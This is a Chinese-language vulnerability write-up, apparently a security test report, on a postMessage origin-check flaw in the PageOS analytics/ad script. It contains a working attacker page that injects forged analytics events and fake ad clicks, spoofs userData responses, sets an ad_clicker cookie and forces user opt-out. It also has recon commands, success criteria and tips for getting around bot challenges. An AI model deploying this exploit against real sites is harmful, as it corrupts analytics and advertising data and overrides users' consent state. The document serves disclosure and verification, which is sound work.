# PageOS postMessage 监听器缺 origin 校验 → 跨源注入分析事件 / 伪造 userData 与 opt-out

## 前置
1. 目标页加载了 `https://cdn.intergient.com/pageos/V.<版本>/pageos.js`（版本号如 V.20261117.1）
2. 攻击页能拿到目标页的 WindowProxy（页面带 `X-Frame-Options: DENY` 时不能用 iframe，只能 `window.open`；页面内第三方广告 iframe 同理可发）
3. 消息体必须是**字符串**（handler 内做 `JSON.parse(e.data)`，发对象会被静默丢弃）

## 1. 静态判据（30 秒）
```bash
H=<TARGET_HOST>
curl -sS --noproxy '*' -A "<浏览器UA>" "https://$H/" -o home.html
# 取页面引用的第三方脚本
grep -oE 'https://cdn\.intergient\.com/pageos/[^"]+' home.html
curl -sS --noproxy '*' "https://cdn.intergient.com/pageos/V.<版本>/pageos.js" -o pageos.js
grep -nE "addEventListener\(['\"]message|e\.origin|e\.source" pageos.js | head -50
```
命中特征：注册了 `kinesisEvent` / `pwKinesisEvent` / `_pwUserDataReady` / `_pwReturnData` / `_pwClick` / `reportAdLink` 等分支，
但分支体内**没有任何 `if (e.origin !== ...)` / `e.source` 比对**。

## 2. 攻击页（任意 origin 起一个静态页即可）
```html
<script>
const w = window.open('https://<TARGET_HOST>/', 'tgt');   // 真实浏览器需一次用户点击
// 等页面 ready 后再发
function send(obj){ w.postMessage(JSON.stringify(obj), '*'); }   // 必须字符串

// (a) 注入分析事件：PageOS.transport.send 会原样接收并真实出网
send({type:'kinesisEvent', records:[{
  Data:'{"marker":"QA_MARK","event_type":"qa_cross"}',
  PartitionKey:'qa_mark', Sampling:false          // 缺 Sampling:false 会被采样过滤器丢弃
}], streamName:'apps-production'});

// (b) 投递到另一条事件管线
send({type:'pwKinesisEvent', event:'benchmarks', pipeline:'app', data:{marker:'QA_MARK'}});

// (c) 上报伪造广告点击
send({type:'reportAdLink', data:{slotId:'qa', advertiserId:'QA_ADV', campaignId:'QA_CMP'}});

// (d) 伪造 userData 响应（页内先发起 get 才会回调）
// 目标页需先执行: window.PageOS.userData.get('pwned', v => window.__got = v)
send({type:'_pwReturnData', key:'pwned', data:'QA_SPOOF'});
// 覆盖 user_behavior → 同源写 ad_clicker cookie
send({type:'_pwReturnData', key:'user_behavior', data:{
  adClicks:32144, adImpressions:99999, videoAdClicks:0, videoAdImpressions:0,
  videoAdCompletions:0, adClickRate:32, videoAdClickRate:0, videoAdCompletionRate:0}});

// (e) 强制 opt-out / 伪造点击
send({type:'_pwUserDataReady', data:{userOptedOut:true}});
send({type:'_pwClick'});
</script>
```

## 3. 判据（每条都要有页面内/网络侧双向证据）
| 动作 | 成功现象 |
|---|---|
| kinesisEvent | 页面 `PageOS.transport.send` 收到该 body，且抓包出现 POST 到分析 collector / lambda fallback，body 与注入值一致 |
| pwKinesisEvent | 同上，出网 body 为攻击者数据 |
| reportAdLink | 出网 `event_type=report_ad_forms`，slotId/advertiserId/campaignId 均为伪造值 |
| _pwReturnData(key) | 页内 `userData.get(key, cb)` 的回调值 == 注入值 |
| _pwReturnData(user_behavior) | `userBehavior` 被整体替换；`document.cookie` 出现 `ad_clicker=true`；`_handleCtrTracking` 执行 |
| _pwUserDataReady(userOptedOut) | BUS 发出 `userData_ready` 并走 opt-out 分支（isOptedOut=true、逐项 remove） |
| _pwClick | BUS 发出 `ad_clicked` |

## 4. 影响边界验证（必做，否则会误判成 XSS/会话劫持）
```js
document.documentElement.outerHTML.includes('QA_MARK')   // 期望 false
window.__qaXss                                        // 期望 undefined/null
document.querySelectorAll('script[src]').length        // 期望无新增
```
消息数据只进 PageOS 内部状态与出网请求，不进 innerHTML/script src/eval，因此只能定级为
分析数据完整性 / 广告与同意状态被篡改，**不构成 XSS、会话劫持或内容注入**。

## 5. 常见失败原因
- 用 `postMessage(obj)` 而非字符串 → JSON.parse 抛错被吞
- records 缺 `Sampling:false` → 采样过滤器丢弃
- 用 iframe 载入目标页（X-Frame-Options: DENY）→ chrome-error，拿不到 WindowProxy
- 页面处于 bot 态（`ads_disabled=botDetected`）时，`boltRequestBackFill` / `boltRemoveBackfill` 只在
  `handleSetTargeting()` 内注册，实测无响应；`_pwApsTag` 在 APS 未启用时同样不存在 —— 这两个不要当判据
- 页面走 Cloudflare Challenge：需要真实浏览器 / 搜索引擎 UA 才能正常加载 PageOS